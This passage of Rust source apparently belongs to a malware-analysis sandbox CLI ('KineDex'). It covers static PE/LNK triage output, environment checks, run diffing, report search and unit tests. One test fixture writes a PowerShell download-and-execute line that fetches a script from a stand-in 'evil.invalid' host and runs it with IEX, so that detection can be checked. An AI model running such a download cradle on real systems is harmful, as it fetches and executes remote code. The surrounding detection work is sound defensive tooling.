        "Sample", "Risk", "Arch", "D-IAT", "ImpHash"
    );
    println!("{}", "-".repeat(108));
    for s in matches {
        let arch = if s.pe.is_pe {
            s.pe.arch.as_str()
        } else if s.lnk.as_ref().is_some_and(|l| l.is_lnk) {
            "LNK"
        } else {
            "non-pe"
        };
        let imph =
            s.pe.import_hash
                .as_deref()
                .map(|h| &h[..h.len().min(16)])
                .unwrap_or("-");
        let caps = if s.capabilities.is_empty() {
            "-".to_string()
        } else {
            truncate_col(&s.capabilities.join(", "), 28)
        };
        println!(
            "{:<30} | {:>3}/100 | {:<9} | {:>5} | {:<18} | {}",
            truncate_col(&s.sample_name, 30),
            s.risk_score,
            arch,
            s.pe.delay_imports.len(),
            imph,
            caps
        );
    }
}

fn run_triage_file(sample: &Path) -> Result<StaticTriageSummary> {
    let meta = std::fs::metadata(sample)
        .with_context(|| format!("failed to inspect {}", sample.display()))?;
    if meta.len() > 64 * 1024 * 1024 {
        anyhow::bail!("sample exceeds 64 MiB static triage limit");
    }
    let bytes =
        std::fs::read(sample).with_context(|| format!("failed to read {}", sample.display()))?;
    let name = sample
        .file_name()
        .and_then(|n| n.to_str())
        .unwrap_or("sample.bin");
    Ok(triage_sample(name, &bytes))
}

fn print_triage_summary(summary: &StaticTriageSummary) {
    println!("=== KineDex Statik Triyaj (Host Güvenli / Salt-Okunur) ===");
    println!("Sample       : {}", summary.sample_name);
    println!("SHA-256      : {}", summary.sample_sha256);
    println!("Size         : {} B", summary.sample_size_bytes);
    println!(
        "Static Risk  : {}/100 ({})",
        summary.risk_score, summary.verdict
    );
    let pe = &summary.pe;
    if pe.is_pe {
        println!(
            "PE Meta      : {} | {} | entropy={:.2} | ASLR={} DEP={} CFG={}",
            pe.arch,
            pe.subsystem,
            pe.file_entropy,
            pe.mitigations.aslr,
            pe.mitigations.dep_nx,
            pe.mitigations.cfg
        );
        if let Some(ep) = &pe.ep_section {
            println!(
                "Entry Point  : section={} (outside_code={})",
                ep, pe.ep_outside_code_section
            );
        } else if pe.ep_outside_code_section {
            println!("Entry Point  : UNMAPPED / outside executable section");
        }
        if !pe.rwx_sections.is_empty() {
            println!("RWX Sections : {}", pe.rwx_sections.join(", "));
        }
        if !pe.delay_imports.is_empty() {
            let dlls: Vec<&str> = pe.delay_imports.iter().map(|d| d.dll.as_str()).collect();
            println!(
                "Delay-IAT    : {} DLL ({})",
                pe.delay_imports.len(),
                dlls.join(", ")
            );
        }
        if let Some(kind) = &pe.overlay_payload_type {
            println!("OverlayType  : {kind} ({} B)", pe.overlay_bytes);
        }
        if !pe.truncated_sections.is_empty() {
            println!("TruncatedSec : {}", pe.truncated_sections.join(", "));
        }
        if let Some(masq) = &pe.masquerade_hint {
            println!("Masquerade   : {masq}");
        }
        if let Some(signer) = &pe.authenticode_signer {
            println!("AuthSigner   : {signer}");
        }
        if let Some(imph) = &pe.import_hash {
            println!("Import Hash  : {imph}");
        }
        if let Some(claimed) = pe.claimed_checksum {
            match pe.computed_checksum {
                Some(calc) if calc == claimed => {
                    println!("PE CheckSum  : 0x{claimed:08x} (VALID)");
                }
                Some(calc) => {
                    println!("PE CheckSum  : 0x{claimed:08x} (MISMATCH computed=0x{calc:08x})");
                }
                None => println!("PE CheckSum  : 0x{claimed:08x}"),
            }
        }
        if !pe.forwarded_exports.is_empty() {
            println!("ForwardedEAT : {}", pe.forwarded_exports.join(", "));
        }
    } else if let Some(lnk) = &summary.lnk {
        println!("Format       : Windows Shortcut (.lnk)");
        if let Some(target) = lnk.target_path.as_deref().or(lnk.relative_path.as_deref()) {
            println!("LNK Target   : {target}");
        }
        if let Some(args) = &lnk.arguments {
            println!("LNK Args     : {args}");
        }
        if let Some(wd) = &lnk.working_dir {
            println!("LNK WorkDir  : {wd}");
        }
        if let Some(show) = &lnk.show_command {
            println!("LNK ShowCmd  : {show}");
        }
    } else {
        println!("Format       : non-pe (entropy={:.2})", pe.file_entropy);
    }
    if !summary.tags.is_empty() {
        println!("Tags         : {}", summary.tags.join(", "));
    }
    if !summary.capabilities.is_empty() {
        println!("Capabilities : {}", summary.capabilities.join(", "));
    }
    if !summary.kill_chain.is_empty() {
        let stages: Vec<String> = summary
            .kill_chain
            .iter()
            .map(|k| format!("{} ({})", k.tactic, k.finding_count))
            .collect();
        println!("Kill-Chain   : {}", stages.join(" -> "));
    }
    if !summary.findings.is_empty() {
        println!("\n=== Statik Bulgular ({}) ===", summary.findings.len());
        for f in &summary.findings {
            println!(
                "- [{}] {} | {} | {}",
                f.severity.label(),
                f.rule_id,
                f.mitre_technique,
                f.title
            );
        }
    }
}

#[derive(Debug)]
struct DoctorReport {
    hypervisors: Vec<kinedex_vm::VmHealth>,
    pre_flight: Option<kinedex_vm::VmHealth>,
    ecosystem: kinedex_ecosystem::EcosystemTools,
}

fn doctor_report_json(report: &DoctorReport) -> serde_json::Value {
    serde_json::json!({
        "hypervisors": report.hypervisors,
        "preFlight": report.pre_flight,
        "ecosystem": report.ecosystem,
    })
}

async fn build_doctor_report(
    backend: Option<BackendArg>,
    vm: String,
    snapshot: String,
    qemu_disk: Option<String>,
    qemu_qmp: Option<String>,
    qemu_overlay: bool,
) -> DoctorReport {
    let hypervisors = probe_hypervisors().await;
    let pre_flight = match backend {
        Some(target_backend) => {
            let kind: VmBackendKind = target_backend.into();
            let cfg = VmConfig {
                vm_name: vm,
                snapshot_name: snapshot,
                qemu_disk_image: qemu_disk.filter(|s| !s.trim().is_empty()),
                qemu_qmp_addr: qemu_qmp.filter(|s| !s.trim().is_empty()),
                qemu_ephemeral_overlay: qemu_overlay,
                ..Default::default()
            };
            Some(verify_vm_prerequisites(kind, &cfg).await)
        }
        None => None,
    };
    let ecosystem = discover_ecosystem_tools();
    DoctorReport {
        hypervisors,
        pre_flight,
        ecosystem,
    }
}

fn print_doctor_report(report: &DoctorReport) {
    println!("=== KineDex Ortam & Hypervisor Kontrolü ===");
    for health in &report.hypervisors {
        let status = if health.available { "OK" } else { "YOK" };
        println!(
            "[{status:3}] {:<34} - {}",
            health.backend.label(),
            health.detail
        );
    }
    if let Some(pre) = &report.pre_flight {
        let st = if pre.available { "OK" } else { "HATA" };
        println!("\n=== VM Ön-Kontrol (Pre-Flight) ===");
        println!("[{st:4}] {:<34} - {}", pre.backend.label(), pre.detail);
    }
    println!("\n=== Dex Ekosistemi (Kardeş Araçlar) ===");
    let tools = &report.ecosystem;
    if let Some(vbin) = &tools.vespdex {
        let val_mode = if tools.vespdex_supports_validate {
            " (+ --validate)"
        } else {
            ""
        };
        println!(
            "[HAZIR  ] VespDex CLI        : {}{val_mode}",
            vbin.display()
        );
    } else {
        println!("[YOK    ] VespDex CLI");
    }
    if let Some(bbin) = &tools.banshee {
        let mode = if tools.banshee_supports_behavior {
            "behavior v1"
        } else {
            "extract"
        };
        println!("[HAZIR  ] Banshee CLI        : {} ({mode})", bbin.display());
    } else {
        println!("[YOK    ] Banshee CLI (extract/behavior) bulunamadı");
    }
    for stale in &tools.banshee_stale_candidates {
        println!(
            "[ESKİ   ] Banshee (extract/behavior yok): {}",
            stale.display()
        );
    }
    if let (Some(node), Some(asph)) = (&tools.node_bin, &tools.asphdex_cli) {
        let bh = if tools.asphdex_supports_behavior_report {
            " + behavior-report"
        } else {
            ""
        };
        println!(
            "[HAZIR  ] AsphDex CLI        : {} {}{bh}",
            node.display(),
            asph.display()
        );
    } else {
        println!("[YOK    ] AsphDex CLI (Node + bin/asphdex.js)");
    }
}

fn added_strings<'a>(a: &'a [String], b: &'a [String]) -> Vec<&'a str> {
    let set_a: BTreeSet<&str> = a.iter().map(String::as_str).collect();
    b.iter()
        .map(String::as_str)
        .filter(|item| !set_a.contains(item))
        .collect()
}

fn format_run_diff(rep_a: &AnalysisReport, rep_b: &AnalysisReport) -> String {
    use std::fmt::Write as _;

    let mut out = String::new();
    let delta = i16::from(rep_b.risk_score) - i16::from(rep_a.risk_score);
    let _ = writeln!(out, "=== KineDex Run Diff ===");
    let _ = writeln!(
        out,
        "A: {} ({}/100, {})\nB: {} ({}/100, {})\nRisk Delta: {delta:+}",
        rep_a.case_id,
        rep_a.risk_score,
        rep_a.verdict,
        rep_b.case_id,
        rep_b.risk_score,
        rep_b.verdict
    );

    if let (Some(ha), Some(hb)) = (
        rep_a
            .static_pe
            .as_ref()
            .and_then(|p| p.import_hash.as_deref()),
        rep_b
            .static_pe
            .as_ref()
            .and_then(|p| p.import_hash.as_deref()),
    ) {
        let state = if ha == hb { "MATCH" } else { "MISMATCH" };
        let _ = writeln!(out, "Import Hash: [{state}] A={ha} | B={hb}");
    }
    if rep_a.non_pe_binary.is_some() || rep_b.non_pe_binary.is_some() {
        let fmt_bin = |b: Option<&kinedex_analyzer::NonPeBinaryMetadata>| {
            b.map_or_else(
                || "none".to_string(),
                |m| format!("{} {} ({}-bit {})", m.format, m.arch, m.bits, m.kind),
            )
        };
        let _ = writeln!(
            out,
            "Non-PE Binary: A={} | B={}",
            fmt_bin(rep_a.non_pe_binary.as_ref()),
            fmt_bin(rep_b.non_pe_binary.as_ref())
        );
    }

    let rules_a: BTreeSet<String> = rep_a
        .findings
        .iter()
        .map(|f| format!("{} ({})", f.rule_id, f.mitre_technique))
        .collect();
    let rules_b: BTreeSet<String> = rep_b
        .findings
        .iter()
        .map(|f| format!("{} ({})", f.rule_id, f.mitre_technique))
        .collect();
    let _ = writeln!(out, "\nRemoved rules (only in A):");
    for r in rules_a.difference(&rules_b) {
        let _ = writeln!(out, "  - {r}");
    }
    let _ = writeln!(out, "Added rules (only in B):");
    for r in rules_b.difference(&rules_a) {
        let _ = writeln!(out, "  + {r}");
    }

    let sections = [
        (
            "New Domains in B",
            added_strings(&rep_a.iocs.domains, &rep_b.iocs.domains),
        ),
        (
            "New Dropped Files in B",
            added_strings(&rep_a.iocs.dropped_files, &rep_b.iocs.dropped_files),
        ),
        (
            "New Registry Keys in B",
            added_strings(&rep_a.iocs.registry_keys, &rep_b.iocs.registry_keys),
        ),
        ("New Tags in B", added_strings(&rep_a.tags, &rep_b.tags)),
        (
            "New Capabilities in B",
            added_strings(&rep_a.capabilities, &rep_b.capabilities),
        ),
        (
            "New JA3 Hashes in B",
            added_strings(&rep_a.iocs.ja3_hashes, &rep_b.iocs.ja3_hashes),
        ),
        (
            "New JA4 Hashes in B",
            added_strings(&rep_a.iocs.ja4_hashes, &rep_b.iocs.ja4_hashes),
        ),
        (
            "New HTTP Requests in B",
            added_strings(&rep_a.iocs.http_requests, &rep_b.iocs.http_requests),
        ),
        (
            "New Mutexes/Pipes in B",
            added_strings(&rep_a.iocs.mutexes_and_pipes, &rep_b.iocs.mutexes_and_pipes),
        ),
        (
            "New Commands in B",
            added_strings(&rep_a.iocs.commands, &rep_b.iocs.commands),
        ),
    ];
    if let (Some(dp_a), Some(dp_b)) = (&rep_a.dynamic_profile, &rep_b.dynamic_profile) {
        let _ = writeln!(
            out,
            "\nDynamic Profile: span={}s->{}s children={}->{} depth={}->{} etw={}->{}",
            dp_a.observed_span_secs,
            dp_b.observed_span_secs,
            dp_a.child_process_count,
            dp_b.child_process_count,
            dp_a.max_process_tree_depth,
            dp_b.max_process_tree_depth,
            dp_a.etw_events,
            dp_b.etw_events
        );
    }
    let mut need_spacer = true;
    for (label, items) in sections {
        if !items.is_empty() {
            if need_spacer {
                let _ = writeln!(out);
                need_spacer = false;
            }
            let _ = writeln!(out, "{label}: {}", items.join(", "));
        }
    }
    out
}

fn print_run_diff(rep_a: &AnalysisReport, rep_b: &AnalysisReport) {
    print!("{}", format_run_diff(rep_a, rep_b));
}

fn collect_batch_targets(inputs: &[PathBuf]) -> Result<Vec<PathBuf>> {
    let mut files = Vec::new();
    for path in inputs {
        if path.is_dir() {
            let mut children = Vec::new();
            for entry in std::fs::read_dir(path)
                .with_context(|| format!("failed to read directory {}", path.display()))?
            {
                let child = entry?.path();
                if child.is_file() {
                    children.push(child);
                }
            }
            children.sort();
            files.extend(children);
        } else if path.is_file() {
            files.push(path.clone());
        } else {
            anyhow::bail!("input path does not exist: {}", path.display());
        }
    }
    Ok(files)
}

fn validate_rules_dir(dir: &Path) -> Result<()> {
    if !dir.is_dir() {
        anyhow::bail!("rules directory does not exist: {}", dir.display());
    }
    let mut files: Vec<PathBuf> = std::fs::read_dir(dir)?
        .filter_map(|e| e.ok().map(|x| x.path()))
        .filter(|p| p.extension().and_then(|e| e.to_str()) == Some("json"))
        .collect();
    files.sort();
    for path in files {
        let raw = std::fs::read_to_string(&path)
            .with_context(|| format!("failed to read {}", path.display()))?;
        let rules: Vec<RuleDefinition> = serde_json::from_str(&raw)
            .with_context(|| format!("invalid rule schema in {}", path.display()))?;
        let mut seen = BTreeSet::new();
        for rule in &rules {
            if rule.id.trim().is_empty() {
                anyhow::bail!("empty rule id in {}", path.display());
            }
            if !seen.insert(rule.id.as_str()) {
                anyhow::bail!("duplicate rule id '{}' in {}", rule.id, path.display());
            }
        }
        println!("[OK] {}: {} rules validated", path.display(), rules.len());
    }
    Ok(())
}

fn truncate_col(val: &str, max: usize) -> String {
    if val.chars().count() <= max {
        val.to_string()
    } else {
        let mut out: String = val.chars().take(max.saturating_sub(3)).collect();
        out.push_str("...");
        out
    }
}

#[derive(Debug, Default)]
struct SearchFilters {
    query: Option<String>,
    mitre: Option<String>,
    tag: Option<String>,
    imphash: Option<String>,
    min_risk: u8,
}

fn report_matches_query(rep: &AnalysisReport, q_lower: &str) -> bool {
    if rep.case_id.to_ascii_lowercase().contains(q_lower)
        || rep.sample_sha256.to_ascii_lowercase().contains(q_lower)
        || rep.verdict.to_ascii_lowercase().contains(q_lower)
        || rep
            .tags
            .iter()
            .any(|t| t.to_ascii_lowercase().contains(q_lower))
    {
        return true;
    }
    if let Some(pe) = &rep.static_pe
        && (pe
            .import_hash
            .as_deref()
            .is_some_and(|h| h.to_ascii_lowercase().contains(q_lower))
            || pe
                .rich_hash
                .as_deref()
                .is_some_and(|h| h.to_ascii_lowercase().contains(q_lower))
            || pe
                .pdb_path
                .as_deref()
                .is_some_and(|p| p.to_ascii_lowercase().contains(q_lower)))
    {
        return true;
    }
    if rep.findings.iter().any(|f| {
        f.rule_id.to_ascii_lowercase().contains(q_lower)
            || f.title.to_ascii_lowercase().contains(q_lower)
            || f.mitre_technique.to_ascii_lowercase().contains(q_lower)
            || f.evidence
                .iter()
                .any(|e| e.to_ascii_lowercase().contains(q_lower))
    }) {
        return true;
    }
    if rep
        .decoded_commands
        .iter()
        .any(|d| d.decoded_text.to_ascii_lowercase().contains(q_lower))
    {
        return true;
    }
    rep.iocs
        .domains
        .iter()
        .chain(rep.iocs.network_endpoints.iter())
        .chain(rep.iocs.dropped_files.iter())
        .chain(rep.iocs.registry_keys.iter())
        .chain(rep.iocs.commands.iter())
        .any(|s| s.to_ascii_lowercase().contains(q_lower))
}

fn search_reports_in_dir(runs_dir: &Path, filters: &SearchFilters) -> Result<Vec<AnalysisReport>> {
    if !runs_dir.is_dir() {
        anyhow::bail!("runs directory does not exist: {}", runs_dir.display());
    }
    let q_lower = filters.query.as_deref().map(str::to_ascii_lowercase);
    let m_lower = filters.mitre.as_deref().map(str::to_ascii_lowercase);
    let t_lower = filters.tag.as_deref().map(str::to_ascii_lowercase);
    let i_lower = filters.imphash.as_deref().map(str::to_ascii_lowercase);

    let mut out = Vec::new();
    for entry in std::fs::read_dir(runs_dir)
        .with_context(|| format!("failed to read runs directory {}", runs_dir.display()))?
    {
        let dir = entry?.path();
        if !dir.is_dir() {
            continue;
        }
        let report_path = dir.join("kinedex-report.json");
        let Ok(raw) = std::fs::read_to_string(&report_path) else {
            continue;
        };
        let Ok(rep) = serde_json::from_str::<AnalysisReport>(&raw) else {
            continue;
        };
        if rep.risk_score < filters.min_risk {
            continue;
        }
        if let Some(tag) = &t_lower
            && !rep
                .tags
                .iter()
                .any(|t| t.to_ascii_lowercase().contains(tag))
        {
            continue;
        }
        if let Some(mitre) = &m_lower
            && !rep
                .findings
                .iter()
                .any(|f| f.mitre_technique.to_ascii_lowercase().contains(mitre))
        {
            continue;
        }
        if let Some(imph) = &i_lower
            && !rep
                .static_pe
                .as_ref()
                .and_then(|p| p.import_hash.as_deref())
                .is_some_and(|h| h.to_ascii_lowercase().contains(imph))
        {
            continue;
        }
        if let Some(q) = &q_lower
            && !report_matches_query(&rep, q)
        {
            continue;
        }
        out.push(rep);
    }
    out.sort_by(|a, b| {
        b.risk_score
            .cmp(&a.risk_score)
            .then_with(|| a.case_id.cmp(&b.case_id))
    });
    Ok(out)
}

fn print_search_results(matches: &[AnalysisReport]) {
    println!(
        "=== KineDex Threat-Hunt Search ({} match) ===",
        matches.len()
    );
    if matches.is_empty() {
        println!("(eşleşen analiz kaydı bulunamadı)");
        return;
    }
    println!(
        "{:<22} | {:>7} | {:<28} | {:<18} | SHA-256",
        "Case ID", "Risk", "Tags", "MITRE"
    );
    println!("{}", "-".repeat(102));
    for rep in matches {
        let tags_str = if rep.tags.is_empty() {
            "-".to_string()
        } else {
            rep.tags.join(",")
        };
        let mitre_set: BTreeSet<&str> = rep
            .findings
            .iter()
            .filter_map(|f| f.mitre_technique.split_whitespace().next())
            .collect();
        let mitre_str = if mitre_set.is_empty() {
            "-".to_string()
        } else {
            mitre_set.into_iter().collect::<Vec<_>>().join(",")
        };
        let sha_short = &rep.sample_sha256[..rep.sample_sha256.len().min(16)];
        println!(
            "{:<22} | {:>3}/100 | {:<28} | {:<18} | {}...",
            truncate_col(&rep.case_id, 22),
            rep.risk_score,
            truncate_col(&tags_str, 28),
            truncate_col(&mitre_str, 18),
            sha_short
        );
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use kinedex_analyzer::BehavioralFinding;

    #[test]
    fn validates_embedded_repo_rules_directory() {
        let repo_rules = Path::new(env!("CARGO_MANIFEST_DIR")).join("../../rules");
        validate_rules_dir(&repo_rules).expect("default_rules.json validates cleanly");
    }

    #[test]
    fn profile_arg_maps_to_expected_sandbox_presets_and_settings() {
        assert_eq!(
            resolve_execution_settings(Some(ProfileArg::Quick), None, false),
            (15, NetworkMode::HostOnlySinkhole, false, true)
        );
        assert_eq!(
            resolve_execution_settings(Some(ProfileArg::Standard), None, false),
            (45, NetworkMode::HostOnlySinkhole, true, true)
        );
        assert_eq!(
            resolve_execution_settings(Some(ProfileArg::Deep), Some(90), false),
            (90, NetworkMode::HostOnlySinkhole, true, true)
        );
        assert_eq!(
            resolve_execution_settings(Some(ProfileArg::Offline), None, false),
            (10, NetworkMode::Disabled, false, false)
        );
    }

    #[test]
    fn search_reports_filters_by_tag_mitre_and_min_risk() {
        let root =
            std::env::temp_dir().join(format!("kinedex-cli-search-test-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&root);
        let run_a = root.join("kinedex-clean");
        let run_b = root.join("kinedex-dropper");
        std::fs::create_dir_all(&run_a).unwrap();
        std::fs::create_dir_all(&run_b).unwrap();

        let clean = AnalysisReport {
            case_id: "kinedex-clean".to_string(),
            sample_sha256: "0".repeat(64),
            sample_size_bytes: 100,
            risk_score: 0,
            verdict: "Clean".to_string(),
            static_pe: None,
            findings: Vec::new(),
            iocs: ExtractedIocs::default(),
            total_events: 0,
            suite_correlation: None,
            screenshots: Vec::new(),
            decoded_commands: Vec::new(),
            quarantined_artifacts: Vec::new(),
            tags: Vec::new(),
            kill_chain: Vec::new(),
            score_breakdown: Vec::new(),
            console_preview: Vec::new(),
            capabilities: Vec::new(),
            static_lnk: None,
            non_pe_binary: None,
            dynamic_profile: None,
        };
        let dropper = AnalysisReport {
            case_id: "kinedex-dropper".to_string(),
            sample_sha256: "f".repeat(64),
            sample_size_bytes: 2048,
            risk_score: 90,
            verdict: "High Risk".to_string(),
            static_pe: None,
            findings: vec![BehavioralFinding {
                rule_id: "KDX-DYN-003".to_string(),
                title: "Dropper".to_string(),
                mitre_technique: "T1105 (Ingress Tool Transfer)".to_string(),
                severity: Severity::High,
                evidence: vec![r"C:\Temp\drop.dll".to_string()],
            }],
            iocs: ExtractedIocs::default(),
            total_events: 4,
            suite_correlation: None,
            screenshots: Vec::new(),
            decoded_commands: Vec::new(),
            quarantined_artifacts: Vec::new(),
            tags: vec!["dropper".to_string()],
            kill_chain: Vec::new(),
            score_breakdown: Vec::new(),
            console_preview: Vec::new(),
            capabilities: Vec::new(),
            static_lnk: None,
            non_pe_binary: None,
            dynamic_profile: None,
        };
        std::fs::write(
            run_a.join("kinedex-report.json"),
            serde_json::to_string(&clean).unwrap(),
        )
        .unwrap();
        std::fs::write(
            run_b.join("kinedex-report.json"),
            serde_json::to_string(&dropper).unwrap(),
        )
        .unwrap();

        let found = search_reports_in_dir(
            &root,
            &SearchFilters {
                tag: Some("dropper".to_string()),
                mitre: Some("T1105".to_string()),
                min_risk: 50,
                ..Default::default()
            },
        )
        .expect("search");
        let _ = std::fs::remove_dir_all(&root);
        assert!(found.len() == 1);
        assert_eq!(found[0].case_id, "kinedex-dropper");
    }

    #[test]
    fn exports_all_eight_soc_artifacts_with_format_all() {
        let dir =
            std::env::temp_dir().join(format!("kinedex-cli-export-all-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        let rep = AnalysisReport {
            case_id: "kinedex-export-all".to_string(),
            sample_sha256: "e".repeat(64),
            sample_size_bytes: 512,
            risk_score: 60,
            verdict: "Medium".to_string(),
            static_pe: None,
            findings: Vec::new(),
            iocs: ExtractedIocs {
                domains: vec!["c2.example.invalid".to_string()],
                ja3_hashes: vec!["0123456789abcdef0123456789abcdef".to_string()],
                ..Default::default()
            },
            total_events: 1,
            suite_correlation: None,
            screenshots: Vec::new(),
            decoded_commands: Vec::new(),
            quarantined_artifacts: Vec::new(),
            tags: vec!["c2-network".to_string()],
            kill_chain: Vec::new(),
            score_breakdown: Vec::new(),
            console_preview: Vec::new(),
            capabilities: Vec::new(),
            static_lnk: None,
            non_pe_binary: None,
            dynamic_profile: None,
        };
        let written = export_all_soc_artifacts(&rep, &dir).expect("export all");
        assert_eq!(written.len(), 10);
        assert!(written.iter().all(|p| p.is_file()));
        assert!(dir.join("iocs.jsonl").is_file());
        assert!(dir.join("sarif-report.json").is_file());
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn run_triage_file_analyzes_pe_and_rejects_zero_false_positives() {
        let dir =
            std::env::temp_dir().join(format!("kinedex-cli-triage-test-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();

        let mut pe = vec![0u8; 0x400];
        pe[0..2].copy_from_slice(b"MZ");
        pe[0x3c..0x40].copy_from_slice(&0x80u32.to_le_bytes());
        pe[0x80..0x84].copy_from_slice(b"PE\0\0");
        pe[0x84..0x86].copy_from_slice(&0x8664u16.to_le_bytes());
        pe[0x86..0x88].copy_from_slice(&1u16.to_le_bytes());
        pe[0x94..0x96].copy_from_slice(&0xf0u16.to_le_bytes());
        pe[0x98..0x9a].copy_from_slice(&0x020bu16.to_le_bytes());
        pe[0x98 + 16..0x98 + 20].copy_from_slice(&0x1010u32.to_le_bytes());
        pe[0x98 + 70..0x98 + 72].copy_from_slice(&0x4140u16.to_le_bytes());
        let sec_off = 0x98 + 0xf0;
        pe[sec_off..sec_off + 5].copy_from_slice(b".text");
        pe[sec_off + 8..sec_off + 12].copy_from_slice(&0x200u32.to_le_bytes());
        pe[sec_off + 12..sec_off + 16].copy_from_slice(&0x1000u32.to_le_bytes());
        pe[sec_off + 36..sec_off + 40].copy_from_slice(&0x6000_0020u32.to_le_bytes());

        let clean_path = dir.join("clean.exe");
        std::fs::write(&clean_path, &pe).unwrap();
        let clean = run_triage_file(&clean_path).expect("triage clean");
        assert_eq!(clean.risk_score, 0);
        assert!(clean.pe.mitigations.aslr);
        assert!(clean.capabilities.is_empty());

        let mut evil = pe;
        evil[0x98 + 16..0x98 + 20].copy_from_slice(&0x4000u32.to_le_bytes());
        evil.extend_from_slice(b" VirtualAllocEx WriteProcessMemory CreateRemoteThread ");
        let evil_path = dir.join("evil.exe");
        std::fs::write(&evil_path, &evil).unwrap();
        let triaged = run_triage_file(&evil_path).expect("triage evil");
        assert!(triaged.risk_score > 0);
        assert!(triaged.pe.ep_outside_code_section);
        assert!(
            triaged
                .capabilities
                .contains(&"Process Injection & Native API".to_string())
        );
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn doctor_report_serializes_valid_json_and_diff_covers_extended_iocs() {
        let rt = tokio::runtime::Builder::new_current_thread()
            .enable_all()
            .build()
            .expect("tokio runtime");
        let doc = rt.block_on(build_doctor_report(
            Some(BackendArg::DryRun),
            "kinedex-win11-sandbox".to_string(),
            "clean-base".to_string(),
            None,
            None,
            false,
        ));
        let json_str =
            serde_json::to_string_pretty(&doctor_report_json(&doc)).expect("doctor json");
        let parsed: serde_json::Value = serde_json::from_str(&json_str).expect("valid json");
        assert!(
            parsed
                .get("hypervisors")
                .and_then(|v| v.as_array())
                .is_some()
        );
        assert_eq!(
            parsed
                .get("preFlight")
                .and_then(|v| v.get("available"))
                .and_then(|v| v.as_bool()),
            Some(true)
        );
        assert!(parsed.get("ecosystem").is_some());

        let rep_a = AnalysisReport {
            case_id: "run-a".to_string(),
            sample_sha256: "a".repeat(64),
            sample_size_bytes: 128,
            risk_score: 10,
            verdict: "Low".to_string(),
            static_pe: None,
            findings: Vec::new(),
            iocs: ExtractedIocs::default(),
            total_events: 1,
            suite_correlation: None,
            screenshots: Vec::new(),
            decoded_commands: Vec::new(),
            quarantined_artifacts: Vec::new(),
            tags: Vec::new(),
            kill_chain: Vec::new(),
            score_breakdown: Vec::new(),
            console_preview: Vec::new(),
            capabilities: Vec::new(),
            static_lnk: None,
            non_pe_binary: None,
            dynamic_profile: None,
        };
        let rep_b = AnalysisReport {
            case_id: "run-b".to_string(),
            sample_sha256: "b".repeat(64),
            sample_size_bytes: 256,
            risk_score: 85,
            verdict: "Critical".to_string(),
            static_pe: None,
            findings: Vec::new(),
            iocs: ExtractedIocs {
                domains: vec!["c2.example.invalid".to_string()],
                ja3_hashes: vec!["4d7a28d6f2263ed61de88ca66eb011e3".to_string()],
                http_requests: vec!["POST /checkin HTTP/1.1".to_string()],
                mutexes_and_pipes: vec!["Global\\KineDexTestMutex".to_string()],
                ..Default::default()
            },
            total_events: 5,
            suite_correlation: None,
            screenshots: Vec::new(),
            decoded_commands: Vec::new(),
            quarantined_artifacts: Vec::new(),
            tags: vec!["c2-network".to_string()],
            kill_chain: Vec::new(),
            score_breakdown: Vec::new(),
            console_preview: Vec::new(),
            capabilities: vec!["Command & Control Communications".to_string()],
            static_lnk: None,
            non_pe_binary: None,
            dynamic_profile: None,
        };
        let diff = format_run_diff(&rep_a, &rep_b);
        assert!(diff.contains("New Tags in B: c2-network"));
        assert!(diff.contains("New Capabilities in B: Command & Control Communications"));
        assert!(diff.contains("New JA3 Hashes in B: 4d7a28d6f2263ed61de88ca66eb011e3"));
        assert!(diff.contains("New HTTP Requests in B: POST /checkin HTTP/1.1"));
        assert!(diff.contains("New Mutexes/Pipes in B: Global\\KineDexTestMutex"));
    }

    #[test]
    fn triage_target_directory_and_sarif_export_work() {
        let dir =
            std::env::temp_dir().join(format!("kinedex-cli-dir-triage-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();

        std::fs::write(dir.join("01-clean.txt"), b"hello safe text file\n").unwrap();
        std::fs::write(
            dir.join("02-evil.ps1"),
            b"$c = New-Object Net.WebClient; $d = $c.DownloadString('http://evil.invalid/s.ps1'); IEX $d; powershell -enc SQBFAFgA\n",
        )
        .unwrap();

        let all = run_triage_target(&dir).expect("dir triage");
        assert_eq!(all.len(), 2);
        let filtered: Vec<&StaticTriageSummary> =
            all.iter().filter(|s| s.risk_score >= 20).collect();
        assert_eq!(filtered.len(), 1);
        assert_eq!(filtered[0].sample_name, "02-evil.ps1");

        let sarif_str = render_triage_sarif(&filtered);
        let sarif: serde_json::Value = serde_json::from_str(&sarif_str).expect("valid sarif json");
        assert_eq!(sarif["version"], "2.1.0");
        assert!(
            sarif["runs"][0]["results"]
                .as_array()
                .is_some_and(|r| !r.is_empty())
        );

        let all_refs: Vec<&StaticTriageSummary> = all.iter().collect();
        let multi_sarif: serde_json::Value =
            serde_json::from_str(&render_triage_sarif(&all_refs)).expect("valid multi sarif");
        assert_eq!(multi_sarif["runs"][0]["properties"]["sampleCount"], 2);

        let rules = load_rules(None);
        let pers_rules = filter_rules_by_tactic(&rules, Some("persistence"));
        assert!(!pers_rules.is_empty());
        assert!(pers_rules.len() < rules.len());

        let ov = build_sinkhole_override(
            SocketAddr::from(([192, 168, 56, 1], 9440)),
            NetworkMode::HostOnlySinkhole,
            None,
            None,
            None,
            None,
            Some(Ipv4Addr::new(192, 168, 56, 55)),
        )
        .expect("explicit sinkhole override");
        assert_eq!(ov.sinkhole_ip, Ipv4Addr::new(192, 168, 56, 55));
        assert_eq!(ov.dns_bind_addr, SocketAddr::from(([192, 168, 56, 1], 53)));
        assert_eq!(
            ov.dot_bind_addr,
            Some(SocketAddr::from(([192, 168, 56, 1], 853)))
        );

        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn cli_parses_smart_idle_and_replay_flags() {
        let analyzed = Cli::try_parse_from([
            "kinedex",
            "analyze",
            "Cargo.toml",
            "--smart-idle",
            "5",
            "--timeout",
            "15",
        ])
        .expect("analyze --smart-idle should parse");
        match analyzed.command {
            Some(Commands::Analyze {
                smart_idle,
                timeout,
                ..
            }) => {
                assert_eq!(smart_idle, Some(5));
                assert_eq!(timeout, Some(15));
            }
            other => panic!("unexpected command: {other:?}"),
        }

        let replayed = Cli::try_parse_from([
            "kinedex",
            "replay",
            "runs/sample/capture.json",
            "--output",
            "runs/replayed",
